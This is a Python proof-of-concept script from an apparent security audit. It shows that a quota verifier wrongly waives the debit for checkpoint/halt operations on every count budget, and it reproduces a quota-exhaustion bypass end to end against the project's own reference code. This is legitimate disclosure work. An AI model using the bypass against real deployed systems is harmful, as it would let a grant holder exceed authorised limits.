#!/usr/bin/env python3
"""
PoC QUOTA-03 (MEDIUM) - `compute_quota_debit` is a hand-written transcription of the normative
`registry/constraints.json` reserve formulas and deviates from them. Main deviation: the zero-debit
exception for `agent/session` `checkpoint`/`halt` is applied to EVERY `seallink/count` quota, not
only to `unit == 'starts'` -> any other count budget on the capability (`operations`, `calls`,
`requests`, ...) is never debited by checkpoint/halt and keeps admitting after it is exhausted.

Normative text
  * registry/constraints.json `standard_quota_kinds[kind=seallink/count].reserve_formula`:
      "0 if (action == 'agent/session' and unit == 'starts' and arguments.get('op') in
       ('checkpoint', 'halt')) else 1"
  * PROFILE-agent-v1 §6.2: checkpoint/halt reserve 0 units **from the `starts` quota**
    (`{"kind":"seallink/count","resource":"<exact target>","unit":"starts"}`).
  * SPEC-06 §2.2 item 1: Phase 1 "computes the profile-defined maximum debit for every quota key
    consumed by the action (`registry/constraints.json` ...)".
  * CONFORMANCE.md §4 (`vectors -> dual-impl`): identical journal commitments byte-for-byte - a
    registry-faithful implementation journals `"amount":"1"` where the reference journals `"0"`.

Verifier: tools/seallink_verifier.py l.644-646
      reserve = 0 if (action == "agent/session" and arguments.get("op") in ("checkpoint", "halt")) else 1
  (no `unit` test). Secondary deviations of the same function (custom/SLIP actions only, shown as
  information): argument precedence `max_output_bytes` before `size_bytes` (registry: `size_bytes`
  first) and acceptance of non-canonical `uint64_str` such as "0000512" (`_parse_quota_uint`).

Attacker: the grant recipient - controls only the signed invocation (`arguments.op`).

Run from the repo root:
    .temp/venv/bin/python audit-artifacts/spec3-auth/poc_quota_03_count_zero_debit_ignores_unit.py
Exit status: 0 iff the main deviation reproduces end-to-end through `admit_and_reserve`.
"""
from __future__ import annotations

import copy
import json
import re
import sys
from pathlib import Path
from typing import Any

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import build_refusal_matrix as brm  # noqa: E402  (imported as a module only; nothing is rebuilt)

GEN = brm.GENESIS_MAIN
T = "station:id/station-a:slot1"
REGISTRY = json.loads((ROOT / "registry" / "constraints.json").read_text(encoding="utf-8"))
FORMULA = {k["kind"]: k["reserve_formula"] for k in REGISTRY["standard_quota_kinds"]}
UINT64_CANON = re.compile(r"\A(0|[1-9][0-9]{0,19})\Z")


class _Args(dict):
    """`arguments['x']` in the registry pseudo-code reads an optional member (absent -> None)."""

    def __missing__(self, key: str) -> None:
        return None


def _parse_uint64_str(raw: Any) -> int:
    if not (isinstance(raw, str) and UINT64_CANON.match(raw) and int(raw) <= 2**64 - 1):
        raise ValueError("QUOTA_EXCEEDED")
    return int(raw)


def registry_debit(action: str, arguments: dict[str, Any], quota: dict[str, Any]) -> str:
    """Evaluate the registry's own `reserve_formula` text (trusted repo data, restricted namespace)."""
    env = {"action": action, "unit": quota["unit"], "arguments": _Args(arguments), "parse_uint64_str": _parse_uint64_str}
    try:
        return str(eval(FORMULA[quota["kind"]], {"__builtins__": {}}, env))  # noqa: S307
    except ValueError as exc:
        return str(exc)


def code_debit(action: str, arguments: dict[str, Any], quota: dict[str, Any]) -> str:
    try:
        return str(sv.compute_quota_debit(action, arguments, quota)[0])
    except ValueError as exc:
        return str(exc)


def session_fixture() -> dict[str, Any]:
    """Stock contract-bound `agent/session` ADMIT fixture + an explicit `operations` budget of 2."""
    f = brm._contract_fx()
    gp = copy.deepcopy(f["bundle"]["grants"][0]["payload"])
    gp["capabilities"][0]["quotas"] = [
        {"kind": "seallink/count", "max": "2", "resource": T, "unit": "operations", "window": "term"},
        {"kind": "seallink/count", "max": "5", "resource": T, "unit": "starts", "window": "term"},
    ]
    brm._reanchor_grant(f, gp)
    return f


def run_ops(ops: list[str]) -> list[tuple[str, str, dict[str, str]]]:
    f = session_fixture()
    v = sv.Tier1Verifier(  # exact vectors/RUNNERS.md §2 defaults
        pinned_network="main", pinned_genesis=GEN, operator_min_depth=1, allow_window_only=False,
        enforce_schemas=True, require_jsonschema=True,
    )
    journal = sv.FencedJournal.from_dict(f["journal"])
    out: list[tuple[str, str, dict[str, str]]] = []
    for i, op in enumerate(ops):
        ip = copy.deepcopy(f["invocation"]["payload"])
        ip["nonce"] = brm._h32(f"poc-quota-03-{i}")
        ip["arguments"] = {"config_sha256": brm._h32("cfg-agreed"), "op": op, "session_slot": "slot1"}
        inv = sl.sign_envelope(ip, [f["_keys"]["agent_req"]["sk"]])
        res = v.admit_and_reserve(inv, f["bundle"], sv.ChainView(f["chain"]), journal, f["executor_cfg"])
        lines = (
            {ln["unit"]: ln["amount"] for ln in journal.entries[-1]["body"]["reservations"]}
            if res.verdict == "ADMIT" else {}
        )
        out.append((op, res.verdict if res.verdict != "REFUSE" else str(res.refusal_code), lines))
    return out


def main() -> int:
    ok = True
    cq = lambda unit: {"kind": "seallink/count", "max": "2", "resource": T, "unit": unit, "window": "term"}  # noqa: E731
    bq = {"kind": "seallink/bytes", "max": "1024", "resource": "blob:x", "unit": "bytes", "window": "term"}
    sess = lambda op: {"config_sha256": "00" * 32, "op": op, "session_slot": "slot1"}  # noqa: E731

    print("== registry formula vs compute_quota_debit (unit dimension)")
    print(f"   registry: {FORMULA['seallink/count']}")
    table = [
        ("agent/session", sess("checkpoint"), cq("starts")),      # control: both 0
        ("agent/session", sess("start"), cq("operations")),       # control: both 1
        ("agent/session", sess("checkpoint"), cq("operations")),  # deviation
        ("agent/session", sess("halt"), cq("operations")),        # deviation
        ("agent/session", sess("checkpoint"), cq("calls")),       # deviation
    ]
    unit_devs = 0
    for action, args, quota in table:
        r, c = registry_debit(action, args, quota), code_debit(action, args, quota)
        unit_devs += r != c
        print(f"   {action} op={args['op']:<10} unit={quota['unit']:<10} registry={r} code={c} {'<-- MISMATCH' if r != c else ''}")
    ok &= unit_devs == 3 and registry_debit(*table[0]) == code_debit(*table[0]) == "0"

    print("== end-to-end (admit_and_reserve): capability quotas = [count/operations max 2, count/starts max 5]")
    print("   negative control - `start` IS debited against `operations`:")
    ctl = run_ops(["start", "start", "start"])
    for row in ctl:
        print("     ", row)
    ok &= [r[1] for r in ctl] == ["ADMIT", "ADMIT", "QUOTA_EXCEEDED"]

    print("   ATTACK - exhaust `operations` (2 starts), then keep operating with checkpoint/halt:")
    att = run_ops(["start", "start", "checkpoint", "halt", "checkpoint", "halt", "checkpoint", "halt"])
    for row in att:
        print("     ", row)
    free_ops = [r for r in att[2:] if r[1] == "ADMIT" and r[2].get("operations") == "0"]
    ok &= len(free_ops) == 6

    print("== secondary deviations (custom / SLIP actions without a closed args schema; informational)")
    for args in ({"size_bytes": "500", "max_output_bytes": "10"}, {"max_bytes": "0000512"}):
        r, c = registry_debit("com.example/blob-put", args, bq), code_debit("com.example/blob-put", args, bq)
        print(f"   seallink/bytes args={json.dumps(args)} registry={r} code={c} {'<-- MISMATCH' if r != c else ''}")

    print()
    print(f"observed     : {len(free_ops)}/6 checkpoint/halt operations ADMITTED with operations-debit \"0\" after the")
    print("               `operations` budget (2) was already exhausted")
    print("spec-expected: registry reserve_formula -> debit 1 per operation on unit `operations`;")
    print("               REFUSE QUOTA_EXCEEDED for every operation after the 2nd")
    print("RESULT:", "VULNERABLE (reproduced)" if ok else "not reproduced")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
